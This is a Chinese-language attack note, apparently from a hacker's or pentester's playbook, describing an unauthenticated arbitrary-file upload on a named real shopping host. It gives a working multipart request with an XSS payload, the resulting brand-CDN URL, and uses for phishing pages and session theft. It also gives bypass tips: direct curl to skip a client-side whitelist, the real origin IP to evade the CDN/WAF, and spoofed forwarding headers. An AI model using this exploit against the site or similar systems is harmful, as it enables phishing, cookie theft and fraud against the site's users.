# 零凭据任意字节上传 + 品牌静态域分发

## 请求
```
POST /shopApi/upload/file HTTP/1.1
Host: 16688.com
Content-Type: multipart/form-data; boundary=----artx

------artx
Content-Disposition: form-data; name="file"; filename="artx.html"
Content-Type: text/html

<svg/onload=alert(document.domain)>
------artx--
```
无 Cookie、无 Authorization、无 CSRF token。

## 响应
```json
{"code":0,"msg":"success","data":{"url":"https://<品牌CDN域>/upload/2026/11/<32hex>.html"}}
```
直接 GET 该 URL 返回 200 + `Content-Type: text/html`（未加 `Content-Disposition: attachment`、
未强制 `text/plain`），HTML/JS 在品牌域下**原地执行**。

## 判据
- 上传接口返回 200 且给出可访问 URL；
- 回读时响应头**没有** `Content-Disposition: attachment`、`X-Content-Type-Options: nosniff`；
- 上传 `.php/.jsp` 通常被拒（对象存储不解析），但 `.html/.svg` 可直出。

## 价值
- 钓鱼：伪造「品牌官方」登录页，域名与真实业务同域，绕过域名信誉检查；
- XSS：若该 CDN 域与业务主域共享 Cookie 作用域，可窃取会话；
- 结合品牌信任，附件/客服场景可投递恶意 HTML。

## 失败常见原因
- 需要登录：部分站点的 `/shopApi/upload/file` 校验 `token` 参数 —— 先匿名打一次确认；
- 后缀白名单在**客户端**（JS）而服务端不校验 —— 这就是本条的核心；
  用 `curl` 直接发 multipart，绕过前端选择器；
- 对象存储对 `.html` 强制 `Content-Disposition` → 降级为仅存储型滥用；
- **必须 `--resolve` 到真实源站**：`--resolve 16688.com:443:43.109.133.202`
  并带全 `X-Forwarded-For`/`X-Real-IP`/`Forwarded` 头族，否则会被 CDN/WAF 的
  地域策略挡回（历史记录 43.109.133.204 亦出现）；
- 走代理 → 000 假阴性。